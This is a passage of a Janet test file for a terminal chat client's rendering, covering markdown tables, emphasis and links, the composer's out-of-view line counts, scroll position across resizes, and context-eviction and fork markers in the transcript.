  (def names ["One" "Two" "Three" "Four" "Five" "Six" "Seven" "Eight" "Nine"])
  (def letters ["A" "B" "C" "D" "E" "F" "G" "H" "I"])
  (def header (seq [[i n] :pairs names] (string "Column " n " " (letters i))))
  (def row (seq [l :in letters] (string/repeat (string/ascii-lower l) 12)))
  (def src (string "| " (string/join header " | ") " |\n|" (string/repeat "---|" 9) "\n| " (string/join row " | ") " |"))
  # The longest label is 14 wide, the values 12: side by side from 33.
  (each w [33 36 40]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (def shown (string/join texts "\n"))
    (check (= 9 (length texts)) (string w ": one row per field:\n" shown))
    (eachp [i label] header
      (def text (get texts i ""))
      (check (and (string/has-prefix? (string " " label " ") text) (string/has-suffix? (row i) text))
             (string w ": the label whole beside its value:\n" shown)))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))))

(deftest "markdown: code and links inside bold, italic or strike keep their own look and lose their markers"
  (defn spans-of [src]
    (def l (first (md/markdown-llines src :width 60)))
    (def [text spans] (md/compact-inline-text (l :text) (l :spans)))
    [text (seq [s :in spans] [(string/slice text (s :start) (s :end)) s])])
  (defn piece [spans word] (find |(= word ($ 0)) spans))
  (let [[text spans] (spans-of "- **Run `make test` first** then go")
        code (piece spans "make test")]
    (check (not (string/find "`" text)) (string "no backtick drawn: " text))
    (check (and code (= :inline-code ((code 1) :tone)) ((code 1) :bold)) (string/format "the code keeps its tone, in bold: %q" code)))
  (let [[text spans] (spans-of "- **Docs: [guide](https://example.com/g)** end")
        link (piece spans "guide")]
    (check (not (string/find "](" text)) (string "no raw link markdown: " text))
    (check (and link (= :link ((link 1) :tone)) (= "https://example.com/g" ((link 1) :link)) ((link 1) :bold))
           (string/format "guide is a bold link: %q" link)))
  (let [[text spans] (spans-of "- ~~old `flag` gone~~ done")
        code (piece spans "flag")]
    (check (and code (= :inline-code ((code 1) :tone)) ((code 1) :strike)) (string/format "struck code keeps its tone: %q" code)))
  (let [[text spans] (spans-of "[https://a.com](https://b.com)")]
    (check (= "https://b.com" (((piece spans "https://a.com") 1) :link)) "a link's label never changes where it goes")))

(deftest "markdown: an emphasis marker inside a code span does not close the emphasis around it"
  (defn spans-of [src]
    (def l (first (md/markdown-llines src :width 60)))
    (def [text spans] (md/compact-inline-text (l :text) (l :spans)))
    [text (seq [s :in spans] [(string/slice text (s :start) (s :end)) s])])
  (defn piece [spans word] (find |(= word ($ 0)) spans))
  (let [[text spans] (spans-of "- _under `code_x` score_ ok")
        code (piece spans "code_x")]
    (check (string/has-suffix? " under code_x score ok" text) (string "both underscores hidden: " text))
    (check (and code (= :inline-code ((code 1) :tone)) ((code 1) :italic)) (string/format "the code is italic: %q" code))
    (check ((get (piece spans "under ") 1 {}) :italic) "the words before the code are italic")
    (check ((get (piece spans " score") 1 {}) :italic) "the words after the code are italic"))
  (let [[text spans] (spans-of "Try **Use `**kwargs`** now")
        code (piece spans "kwargs")]
    (check (= "Try Use **kwargs now" text) (string "only the bold markers hidden: " text))
    (check (and code (= :inline-code ((code 1) :tone)) ((code 1) :bold)) (string/format "the code is bold: %q" code))
    (check (not ((get (piece spans " now") 1 {}) :bold)) "the bold ends after the code"))
  (let [[text spans] (spans-of "*a `b*c` d* e")]
    (check (= "a b*c d e" text) (string "an italic around code with a star: " text))))

(deftest "the boxed composer on a 14-row window spends its pad rows on draft lines out of view, counted inline"
  (defn draft-rows [w h row]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size w h))
    (ig/ingest-submitted-prompt (model :state) "hello there")
    (frame/render-state model)
    (editor/insert (model :editor) "first line\nsecond line\nthird line\nfourth line\nfifth line")
    (when row (put (model :editor) :row row) (put (model :editor) :col 0))
    [model (map mouse/plain-frame-row (frame/compose-frame model))])
  (let [[model rows] (draft-rows 80 14 nil)
        at (find-index |(string/has-prefix? "  ↑2 third line" $) rows)
        said (string/format "%q" rows)]
    (check at (string "both pad rows go to the lines above the caret's, the rest counted: " said))
    (check (and at (string/has-prefix? "     fourth line" (get rows (inc at) ""))) (string "the next line under it: " said))
    (check (and at (string/has-prefix? "     fifth line" (get rows (+ at 2) ""))) (string "the caret's line under that: " said))
    (check (not (find |(string/find "lines above" $) rows)) (string "no row given to the count: " said))
    (check (and at (deep= [15 (+ at 2)] (tuple ;(model :parked-cursor)))) (string/format "the caret on the fifth line's end: %q" (model :parked-cursor))))
  (let [[model rows] (draft-rows 60 14 0)
        at (find-index |(string/has-prefix? "   > first line" $) rows)
        said (string/format "%q" rows)]
    (check at (string "the caret's first line in the top row: " said))
    (check (and at (string/has-prefix? "     second line" (get rows (inc at) ""))) (string "the next line under it: " said))
    (check (and at (string/has-prefix? "     third line" (get rows (+ at 2) ""))
                (string/has-suffix? "↓2" (string/trimr (get rows (+ at 2) ""))))
           (string "both pad rows go to the lines below, the rest counted: " said))
    (check (and at (deep= [5 at] (tuple ;(model :parked-cursor)))) (string/format "the caret on the first line's start: %q" (model :parked-cursor))))
  (let [[model rows] (draft-rows 60 14 2)
        said (string/format "%q" rows)]
    (check (find |(string/has-prefix? "  ↑1 second line" $) rows) (string "one line above counted: " said))
    (check (find |(and (string/has-prefix? "     fourth line" $) (string/has-suffix? "↓1" (string/trimr $))) rows)
           (string "the line below counted at the last row's end: " said))
    (check (not (find |(string/find " below" $) rows)) (string "no row given to it: " said))))

(deftest "← or → in a list with no search and nothing typed is no typing: no note, and Enter still picks"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (var picked nil)
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1) (dialog/picker-row :label "Two" :value 2)]
                             (fn [m v] (set picked v) nil))
  (frame/update model (msg/key :left))
  (frame/update model (msg/key :right))
  (check (not (string/find "takes no typing" (screen))) (screen))
  (frame/update model (msg/key :enter))
  (check (= 1 picked) "Enter picks the highlighted row"))

(deftest "the boxed composer at 30 columns still marks the draft going on below when its last row is full"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 30 14))
  (ig/ingest-submitted-prompt (model :state) "say hi")
  (frame/render-state model)
  (editor/insert (model :editor) "please look at the failing tests in the repo and fix every one of them carefully")
  (put (model :editor) :row 0) (put (model :editor) :col 0)
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def at (find-index |(string/find "> please look" $) rows))
  (def said (string/format "%q" rows))
  (check at (string "the draft's first row shows: " said))
  (def last-text (when at (last (take-while |(not= "" (string/trim $)) (array/slice rows at)))))
  # One line, no line of it wholly below: an … says it goes on.
  (check (and last-text (string/has-suffix? "…" (string/trimr last-text)))
         (string "its last row shown ends on an … for the rest of the line below: " said)))

(deftest "the composer's ↑N and ↓N count the draft's lines out of view, not its wrapped rows"
  (def long (string/join (seq [i :range [0 26]] (string "word" i)) " "))
  (defn rows-of [w h draft &opt top]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size w h))
    (editor/insert (model :editor) draft)
    (when top (put (model :editor) :row 0) (put (model :editor) :col 0) (put (model :editor) :offset 0))
    (map |(string/trim (mouse/plain-frame-row $)) (frame/compose-frame model)))
  (each [w h] [[60 16] [30 8]]
    # The caret on H: the long line is one line above B, however many
    # rows it wraps to -- the row the view opens on counts the lines
    # over it.
    (def rows (rows-of w h (string long "\nB\nC\nD\nE\nF\nG\nH")))
    (def opens (find |(string/has-prefix? "↑" $) rows))
    (def [n letter] (or (and opens (peg/match ~(* "↑" (number :d+) " " (<- :w) -1) opens)) []))
    (check (and n (= n (index-of letter ["" "B" "C" "D" "E" "F" "G" "H"])))
           (string/format "%dx%d: the count is the lines above the one shown: %q" w h rows))
    # The caret on A: below G, the long line is one line.
    (def rows (rows-of w h (string "A\nB\nC\nD\nE\nF\nG\n" long) true))
    (def g (find |(peg/match ~(* "G" (any (* :s+ :S+)) -1) $) rows))
    (check (if (= w 60) (and g (peg/match ~(* "G" :s+ "↓1" -1) g)) (or (nil? g) (peg/match ~(* "G" :s+ "↓1" -1) g)))
           (string/format "%dx%d: one line below G: %q" w h rows)))
  # A view opening inside a line: the lines wholly above, then an … that
  # says the row goes on from a line begun above it.
  (def rows (rows-of 60 16 (string "A\nB\n" long "\nD\nE\nF\nG\nH")))
  (check (find |(string/has-prefix? $ "↑2…word") rows) (string/format "two lines above, then the long line's rest: %q" rows)))

(deftest "markdown: a fence indented to a numbered item's column is the item's code slab, its long line wrapping under the code"
  # `1. x' then `    ```bash': the fence stood 4 columns in, past the 3
  # a fence may, and drew as text, its marks shown and its wraps at the margin.
  (def t (string "1. First item with a code block:\n\n    ```bash\n    echo \"" (string/repeat "abcdefghi " 11) "xyz\"\n    ```\n\n"
                 "2. Second item\n\n    A continuation paragraph of the second item, long enough to wrap at forty columns.\n\nAfter."))
  (each w [100 60 40]
    (def lines (md/markdown-llines t :width w))
    (def said (string/format "%d: %q" w (map |($ :text) lines)))
    (check (not (some |(string/find "```" ($ :text)) lines)) (string "no fence marks shown: " said))
    (def lab (find |(= "bash" (string/trim ($ :text))) lines))
    (check (and lab (= :code (lab :role))) (string "the bash label on a slab: " said))
    (def code (find |(string/find "echo" ($ :text)) lines))
    (check (and code (= :code (code :role))) (string "the echo line on the slab: " said))
    (defn col [r word] (uitext/display-width (string/slice r 0 (string/find word r))))
    (def [_ plains] (lay/lline-rows code w))
    (def at (col (first plains) "echo"))
    (check (> (length plains) 1) (string/format "%d: it wraps: %q" w plains))
    (each r (array/slice plains 1)
      (check (= at (col r (if (string/find "abcdefghi" r) "abcdefghi" "xyz"))) (string/format "%d: a wrapped row stands under the code: %q" w plains)))
    (def para (find |(string/find "A continuation" ($ :text)) lines))
    (def [_ prows] (lay/lline-rows para w))
    (def pat (string/find "A continuation" (first prows)))
    (each r (array/slice prows 1)
      (check (= pat (do (var i 0) (while (= 32 (in r i)) (++ i)) i))
             (string/format "%d: the item's paragraph wraps under its start: %q" w prows)))
    (check (= :prose ((find |(= "After." ($ :text)) lines) :role)) (string "the list ends: " said))))

(deftest "a listed call's ↓ count leaves out the [text: …] header the model reads"
  (put lay/scope :now-ms nil)
  (defn down [text]
    ((lay/call-line-parts (table :kind :tool-call :tool-name "eval" :tool-status "complete"
                                 :tool-args "{\"code\":\"(sh \\\"pwd\\\")\"}" :text text)) 4))
  (check (= "↑ 1 ↓ 1 line" (down "[text: 1 line, 15 characters]\n/home/user/work\n")) "pwd: one line of output")
  (check (= "↑ 1 ↓ 3 lines" (down "[text: 3 lines, 20 characters]\na.md\nb.py\nc.txt\n")) "ls: three file names")
  (check (= "↑ 1 ↓ 2 lines" (down "[text] is a word\nnext")) "a result that only looks like one keeps every line"))

(deftest "scrolled back, ctrl+o keeps the line at the top in both views"
  (def model (m/make-model :session-id "s-v"))
  (frame/update model (msg/window-size 100 30))
  (def fruits (string/join (seq [n :range [1 46]] (string n ". fruit " n)) "\n\n"))
  (var pos 0)
  (defn fold [type payload turn]
    (++ pos)
    (frame/fold-event model {"type" type "session_id" "s-v" "payload" payload
                             "metadata" {"turn_id" turn "log_position" pos "occurred_at" "2026-01-01T10:00:00.000Z"}}))
  (fold "turn.input_committed" {"content" [{"type" "text" "text" "fruits"}] "disposition" "started" "role" "user"} "t1")
  (fold "turn.assistant_message_completed" {"message" {"content" fruits "reasoning" "weighing the fruits\nsecond thought\nthird thought"}} "t1")
  (fold "turn.completed" {} "t1")
  (fold "turn.input_committed" {"content" [{"type" "text" "text" "run them"}] "disposition" "started" "role" "user"} "t2")
  (each id ["c1" "c2"]
    (fold "turn.tool_call_started" {"call-id" id "tool-name" "eval" "arguments" "{\"form\":\"(+ 1 2)\"}"} "t2")
    (fold "turn.tool_result" {"call-id" id "tool-name" "eval" "result" (string/join (seq [n :range [0 6]] (string "out " n)) "\n")} "t2"))
  (fold "turn.assistant_message_completed" {"message" {"content" "done"}} "t2")
  (fold "turn.completed" {} "t2")
  (frame/render-state model)
  (defn top-line []
    (def band (model :band))
    (def plains (band :plains))
    (find |(string/find "fruit " (string $)) (array/slice plains (min (length plains) (m/band-window-content-top band)))))
  (frame/scroll-transcript model :page-up)
  (frame/scroll-transcript model :page-up)
  (def before (top-line))
  (check (and before (not (string/find "fruit 1\b" before))) (string "scrolled into the list: " before))
  (frame/update model (msg/key "o" :mod msg/mod-ctrl))
  (check (= :developer (model :tool-detail)) "ctrl+o switched to Developer view")
  (check (= before (top-line)) (string "Developer view keeps the line: " before " vs " (top-line)))
  (frame/update model (msg/key "o" :mod msg/mod-ctrl))
  (check (= before (top-line)) (string "back in Standard on the same line: " before " vs " (top-line))))

(deftest "layout: a tool output's omission counts the lines it hides, not their wrapped rows"
  (put lay/scope :detail :developer)
  (def seq90 (string/join (map string (range 1 91)) ","))
  (def out (string/join [seq90 "total 891276" "." ".." "-rwxr-xr-x 1 root root 2to3-3.11" "ls: write error: Broken pipe"] "\n"))
  (def row (ig/make-row {:kind :tool-call :tool-name "sh" :tool-args "{\"command\":\"seq\"}" :tool-status "completed"
                         :tool-call-id "c10" :text out}))
  (def [_ plains] (lay/llines-rows (lay/tool-output-llines row 76) 76))
  (def omission (find |(string/find "click to expand" $) plains))
  # Two rows of the long line shown, its rest and three lines hidden, two
  # whole lines at the end: four of the six lines are not shown whole.
  (check (and omission (string/find "+4 lines (click to expand)" omission)) (string/format "%j" plains))
  (put lay/scope :detail :standard))

(deftest "a short window's one-row composer shows as much of the caret's line as the row holds, not just its last wrapped piece"
  (def long "Please explain how the rendering pipeline handles wide tables in narrow windows ok")
  (each [w h draft least] [[80 12 long 71] [80 7 long 71] [40 12 "abcdefghijabcdefghijabcdefghijab" 31]]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size w h))
    # The band's rows hold the transcript: the draft keeps to one row.
    (ig/ingest-submitted-prompt (model :state) (string/join (seq [i :range [0 14]] (string "earlier line " i)) "\n"))
    (frame/render-state model)
    (editor/insert (model :editor) draft)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def tail (string/slice draft (- (length draft) least)))
    (def row (find |(string/find tail $) rows))
    (check (and row (string/has-prefix? ">…" (string/trim row)))
           (string/format "%dx%d: at least its last %d characters, an … after the > where it is cut: %q" w h least rows))
    (def [x] (editor/cursor-screen-position (model :editor)))
    (check (= x least) (string/format "%dx%d: the caret after the text, at column %q" w h x))))

(deftest "scrolled up in a reply of prose, code and a table, a resize keeps the line at the top: a paragraph's first row, a table row's record"
  (def model (m/make-model :session-id "s-a"))
  (frame/update model (msg/window-size 120 36))
  (def reply (string "# Rendering\n\n- first point about the pipeline\n- second point about its tables\n\n"
                     "```python\ndef run(argument_number_one, argument_number_two):\n    return argument_number_one + argument_number_two\n```\n\n"
                     "| Column One | Column Two | Column Three | Column Four | Column Five | Column Six |\n|---|---|---|---|---|---|\n"
                     "| This cell contains a long line of words | Another cell that also goes on a while | A third cell filled with descriptive words | Fourth | Fifth cell text | Sixth |\n"
                     "| Row two first cell has a good number of words in it | Row two second cell | Row two third | Four | Five | Six |\n"
                     "| Row three first cell | Row three second cell with words | Row three third | Four | Five | Six |\n\n"
                     "The word Supercalifragilisticexpialidocious appears here, and again a long run of plain words follows it so the paragraph wraps at every width, and a last word ends this paragraph.\n\n```\n"
                     (string/join (seq [k :range [0 20]] (string "step " k)) "\n") "\n```"))
  (each [n text answer] [[10 "explain" reply] ;(seq [k :range [0 12]] [(+ 12 (* 2 k)) (string "Run sleep " k " then say done") "done"])]
    (frame/fold-event model {"type" "turn.input_committed" "session_id" "s-a"
                             "payload" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"}
                             "metadata" {"turn_id" (string "t" n) "log_position" n "occurred_at" "2026-01-01T10:00:00.000Z"}})
    (frame/fold-event model {"type" "turn.assistant_message_completed" "session_id" "s-a"
                             "payload" {"message" {"content" answer}}
                             "metadata" {"turn_id" (string "t" n) "log_position" (inc n) "occurred_at" "2026-01-01T10:00:01.000Z"}}))
  (frame/render-state model)
  (defn top [] (let [band (model :band)] (string (get (band :plains) (m/band-window-content-top band)))))
  (defn open-on [words]
    (def band (model :band))
    # As a scroll does, the place pinned before is spent.
    (put model :transcript-pin nil)
    (put model :follow-bottom false)
    (m/band-window-open-on band (find-index |(string/find words (string $)) (band :plains))))
  (open-on "The word Supercal")
  (each [w h] [[100 36] [60 36] [60 24] [60 20] [120 36]]
    (frame/update model (msg/window-size w h))
    (check (string/find "The word Supercal" (top)) (string/format "%dx%d: the paragraph's first row at the top: %q" w h (top))))
  (open-on "This cell")
  (frame/update model (msg/window-size 80 36))
  (check (string/find "This cell" (top)) (string/format "80x36: the table's first row now a record, its first row at the top: %q" (top)))
  (frame/update model (msg/window-size 120 36))
  (check (string/find "This cell" (top)) (string/format "120x36: and the row again: %q" (top))))

(deftest "scrolled up to a paragraph, a resize to a window that pins the prompt over it keeps the paragraph as the first row drawn"
  (def model (m/make-model :session-id "s-p"))
  (frame/update model (msg/window-size 120 24))
  (def prompt (string "Reply with exactly this markdown and nothing else, every line of it as written here:\n"
                      (string/join (seq [k :range [0 8]] (string "line " k " of the prompt asks for words that wrap on a narrow window")) "\n")
                      "\nand end with pneumonoultramicroscopicsilicovolcanoconiosis twice."))
  (def reply (string "# Words\n\n"
                     (string/join (seq [k :range [0 6]] (string "Paragraph " k " runs on with plain words so that it wraps at a narrow width and reads as prose.")) "\n\n")
                     "\n\nThis paragraph tests long words: pneumonoultramicroscopicsilicovolcanoconiosis and more plain words after it.\n\n"
                     (string/join (seq [k :range [0 4]] (string "Closing paragraph " k " has a few more plain words.")) "\n\n")))
  (each [n text answer] [[10 prompt reply] ;(seq [k :range [0 16]] [(+ 12 (* 2 k)) (string "Run sleep " k " then say done") "done"])]
    (frame/fold-event model {"type" "turn.input_committed" "session_id" "s-p"
                             "payload" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"}
                             "metadata" {"turn_id" (string "t" n) "log_position" n "occurred_at" "2026-01-01T10:00:00.000Z"}})
    (frame/fold-event model {"type" "turn.assistant_message_completed" "session_id" "s-p"
                             "payload" {"message" {"content" answer}}
                             "metadata" {"turn_id" (string "t" n) "log_position" (inc n) "occurred_at" "2026-01-01T10:00:01.000Z"}}))
  (frame/render-state model)
  (defn drawn [] (let [band (model :band)] (string (get (band :plains) (m/band-window-content-top band)))))
  (def band (model :band))
  (put model :transcript-pin nil)
  (put model :follow-bottom false)
  (m/band-window-open-on band (find-index |(string/find "This paragraph tests" (string $)) (band :plains)))
  (check (string/find "This paragraph tests" (drawn)) (string/format "120x24: the paragraph drawn first: %q" (drawn)))
  (each [w h] [[60 24] [60 20] [120 24]]
    (frame/update model (msg/window-size w h))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (string/find "This paragraph tests" (drawn))
           (string/format "%dx%d: the paragraph is the first row drawn, under any pin:\n%s" w h (string/join rows "\n")))
    (check (some |(string/find "This paragraph tests" $) rows)
           (string/format "%dx%d: and it shows:\n%s" w h (string/join rows "\n")))))

(deftest "layout: an eviction whose kept turn was undone paints nothing, and leaves the count measured"
  (defn ev [type turn payload]
    {"type" type "metadata" {"turn_id" turn "occurred_at" "2026-01-01T10:00:00.000Z"} "payload" payload})
  (defn turn [st id]
    (ig/apply-event st (ev "turn.started" id {}))
    (ig/apply-event st (ev "turn.input_committed" id {"content" (string "prompt " id) "disposition" "started" "role" "user"}))
    (ig/apply-event st (ev "turn.usage" id {"input" 1000 "output" 10}))
    (ig/apply-event st (ev "turn.completed" id {})))
  (def fact {"type" "session.context.evicted" "metadata" {"occurred_at" "2026-01-01T10:00:01.000Z"}
             "payload" {"turns" ["t1"] "evicted-tokens" 2000 "reason" "operator_requested" "retained-turn-id" "t2"}})
  (defn plains [st] ((lay/transcript-line-table (lay/project-state st :width 100)) 1))
  # The kept turn on the chain: the eviction holds and paints.
  (def held (ig/make-state))
  (turn held "t1") (turn held "t2")
  (ig/apply-event held fact)
  (check (find |(string/find "◆ Context evicted · 1 turn · ~2k tokens" $) (plains held)) (string/join (plains held) "\n"))
  # An /undo past t2 replays only t1: the engine has t1 back in the context.
  (def undone (ig/make-state))
  (turn undone "t1")
  (ig/apply-event undone fact)
  (def rows (plains undone))
  (check (not (find |(string/find "◆ Context" $) rows)) (string/join rows "\n"))
  (check (not (find |($ :evicted-p) (ig/transcript-rows undone))) "no row reads as evicted")
  (check (not (get-in undone [:context-usage :stale])) "the round's count stands: no estimate tilde")
  # A fact some of whose turns are off this chain shows no token figure it no longer means.
  (def part (ig/make-state))
  (turn part "t1") (turn part "t2")
  (ig/apply-event part (put-in (merge fact) ["payload"] (merge (fact "payload") {"turns" ["t-off" "t1"]})))
  (check (find |(string/find "◆ Context evicted · 1 turn · /evict" $) (plains part)) (string/join (plains part) "\n")))

(deftest "markdown: a wrapped grid has a rule under its header, so without colour the header does not read as the first row's top"
  (def en (string "| Name | Status | Owner | Description |\n|---|---|---|---|\n"
                  "| Alpha Node | In Progress | Jane Smith | Handles the primary ingestion pipeline for all incoming events |\n"
                  "| Beta | Done | Li | Short |"))
  (def lines (md/markdown-llines en :width 53))
  (def texts (map |(string ($ :text)) lines))
  (def alpha (find-index |(string/find "Alpha" $) texts))
  (check (and alpha ((lines (dec alpha)) :rule))
         (string "a rule stands between the header and the Alpha row\n" (string/join texts "\n")))
  (check (= 1 (length (filter |($ :rule) (array/slice lines 0 alpha)))) "one rule under the header, no more")
  # A table that fits keeps its rows ruleless, under its header too.
  (def fits (md/markdown-llines "| A | B |\n|---|---|\n| one | two |\n| three | four |" :width 80))
  (check (not (some |($ :rule) fits)) "a table that does not wrap has no rule"))

(deftest "a short window's one-row composer fills its row to the marker, and keeps its > where it slides past the first line's start"
  (def draft "This is a long draft that will wrap over several rows of the composer for sure, more words here and more")
  (defn composer-row [w h k]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size w h))
    (ig/ingest-submitted-prompt (model :state) (string/join (seq [i :range [0 14]] (string "earlier line " i)) "\n"))
    (frame/render-state model)
    (editor/insert (model :editor) draft)
    (frame/update model (msg/key k))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (find |(string/find (if (= k :home) "This is" "more words") $) rows))
  # ` will' fits before the far-right …: it went down a row, 8 columns blank.
  (def home (composer-row 40 12 :home))
  (check (and home (string/find "> This is a long draft that will" home) (string/has-suffix? "… " home))
         (string/format "40x12 Home: %q" home))
  # Slid to the caret at the end, the row is still the prompt's first line.
  (each h [8 12]
    (def end (composer-row 40 h :end))
    (check (and end (string/find ">…sure, more words here and more" end))
           (string/format "40x%d End: the > stays, the … after it: %q" h end))))

(deftest "on a short band, PgDn at the end of a long list reply shows its 'Worked for' summary, and it stays through the next frame"
  (each [w h] [[80 16] [50 20]]
    (def model (m/make-model :session-id "s"))
    (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "Write 10 numbered short lines about owls" :text-rev 0})
    (array/push (get-in model [:state :tail-rows])
                @{:kind :text :role "assistant" :text-rev 0
                  :text (string/join (seq [i :range [1 11]] (string i ". Owls are birds with a fact numbered " i " that wraps on narrow windows.")) "\n")})
    (array/push (get-in model [:state :tail-rows])
                @{:kind :finish-divider :text "" :outcome "completed" :worked @{:outcome "completed" :elapsed-ms 4800 :usage {:input 7400}}})
    (put model :transcript-dirty true)
    (frame/update model (msg/window-size w h))
    (frame/render-state model)
    (defn summary [] (find |(string/find "Worked for 4.8s" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (check (nil? (summary)) (string/format "%dx%d: the band ends on the reply on its own" w h))
    (frame/update model (msg/key :page-down))
    (check (summary) (string/format "%dx%d: PgDn at the end shows the summary" w h))
    (frame/render-state model)
    (check (summary) (string/format "%dx%d: the next frame keeps it" w h))))

(deftest "the landing under 32 columns drops the mark alone: its fact rows show and run, and the version ends on a whole part"
  (each [w h facts] [[30 30 3] [31 30 3] [24 24 3] [30 14 3] [30 9 1] [32 30 3]]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "medium"})
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def shown (string/format "%dx%d:\n%s" w h (string/join rows "\n")))
    (def at (find-index |(string/find "/cells " $) rows))
    (check (= facts (count |(peg/find ~(* "/" (+ "profile" "cells" "generations") " ") $) rows)) shown)
    (when at
      (check (find |(= "cells" ($ 1)) (model :home-links)) (string "/cells runs on a click, " shown)))
    (check (= (>= w 32) (truthy? (find |(string/find "█" $) (array/slice rows 0 (or at 3))))) (string "the mark, " shown))
    (check (= (>= w 32) (truthy? (model :home-mark-row))) (string "the mark's glow row, " shown))
    (def version (find |(peg/match ~(* (any " ") "v" :d) $) rows))
    (check (and version (not (string/find "…" version))) (string "the version, " shown))))

(deftest "frame: a stored fork's line stands after the eviction it carries from its parent, before its own turns"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 40))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn turn-evs [sid id text]
    (map |@{"session_id" sid "event" $}
         [(ev "turn.started" {"model" "m1" "provider" "mock"} id)
          (ev "turn.input_committed" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"} id)
          (ev "turn.completed" {"rounds" 1} id)]))
  (defn own [type p] @{"session_id" "s-1" "event" (ev type p nil)})
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn at [s] (find-index |(string/find s $) (rows)))
  (def evicted {"turns" ["t1"] "evicted-tokens" 1100 "carried" true})
  (def parent [@{"session_id" "s-P" "event" (ev "session.created" {} nil)}
               ;(turn-evs "s-P" "t1" "say one") ;(turn-evs "s-P" "t2" "say two")])
  # The fork's own log as the gateway stores it: its birth, the evictions it
  # carries, then its own facts.
  (def from {"session_id" "s-P" "title" "say one" "turn_id" "t2" "turns" 2})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" from
            "accumulated_frames" [;parent (own "session.created" {}) (own "session.context.evicted" evicted)
                                  ;(turn-evs "s-1" "t3" "say three")]})
  (check (and (at "◆ Context evicted") (at "◆ Forked from") (at "say three")
              (< (at "say two") (at "◆ Context evicted") (at "◆ Forked from") (at "say three")))
         (string/format "the parent's eviction, the fork line, the fork's turn: %q" (rows)))
  # An eviction made in the fork is its own: after its line.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" from
            "accumulated_frames" [;parent (own "session.created" {}) ;(turn-evs "s-1" "t3" "say three")
                                  (own "session.context.evicted" {"turns" ["t1"] "evicted-tokens" 1100})]})
  (check (and (at "◆ Context evicted") (< (at "◆ Forked from") (at "say three") (at "◆ Context evicted")))
         (string/format "the fork's own eviction stays below its line: %q" (rows))))

(deftest "markdown: a star, a tilde or an underscore that marks nothing is drawn as written"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 100)))
  (each src ["Area is 2 * 3 * 4 = 24" "SELECT * FROM a; SELECT * FROM b;" "a ~~ b ~~ c, 5 ** 2 ** 3"
             "Rename *.js and *.ts files, keep src/**/*.py and test/**/*.py too." "src/*_test.go and lib/*_test.go"
             "__init__.py or __main__.py stay as named, snake_case_name too" "count(*) and sum(*)" "copy *.* and *.test.* over"
             "f(*a, **k), g(*b,*c), h(_), i(_)" "/* a */ and /* b */" "a regex .*foo.* here"]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (defn styled [src key]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    (map |(string/slice text ($ :start) ($ :end)) (filter |($ key) spans)))
  (each [src key want] [["a **bold** b" :bold "bold"] ["a *em* b" :italic "em"] ["a _private_ b" :italic "private"]
                        ["a __strong words__ b" :bold "strong words"] ["***both***" :italic "both"] ["(**x**)," :bold "x"] ["and/**or**" :bold "or"]
                        ["**/usr/bin**, y" :bold "/usr/bin"] ["**Note:**text" :bold "Note:"] ["**加粗。**后面" :bold "加粗。"]
                        ["**https://x.y/z** a" :bold "https://x.y/z"]]
    (check (deep= @[want] (styled src key)) (string/format "%s: %q" src (styled src key))))
  (check (deep= @["a " "b" " c"] (styled "*a **b** c*" :italic)) "bold inside italic closes neither early"))

(deftest "markdown: a named link opens its whole address, whatever parentheses, title or brackets it is written with"
  (defn links [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |[(string/slice text ($ :start) ($ :end)) ($ :link)] (filter |($ :link) spans))])
  (def src "Read [Foo (bar)](https://en.wikipedia.org/wiki/Foo_(bar)) and [titled](https://example.com/t \"A title\") and [arr[0] docs](https://example.com/arr) now.")
  (check (deep= ["Read Foo (bar) and titled and arr[0] docs now."
                 ["Foo (bar)" "https://en.wikipedia.org/wiki/Foo_(bar)"] ["titled" "https://example.com/t"] ["arr[0] docs" "https://example.com/arr"]]
                (links src))
         (string/format "%q" (links src)))
  (check (deep= ["x" ["x" "https://a.b/?c=1&d=2"]] (links "[x](<https://a.b/?c=1&amp;d=2> 'T')")) (string/format "%q" (links "[x](<https://a.b/?c=1&amp;d=2> 'T')")))
  (check (string/has-suffix? "/my%20file.md" (get-in (links "[f](my file.md)") [1 1] "")) "a file's name may have blanks")
  (check (deep= ["[a](https://x.y/((("] [(first (links "[a](https://x.y/((("))]) "an unclosed one stays as written"))

(deftest "markdown: a code span closes on as many backticks as open it"
  (defn code [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
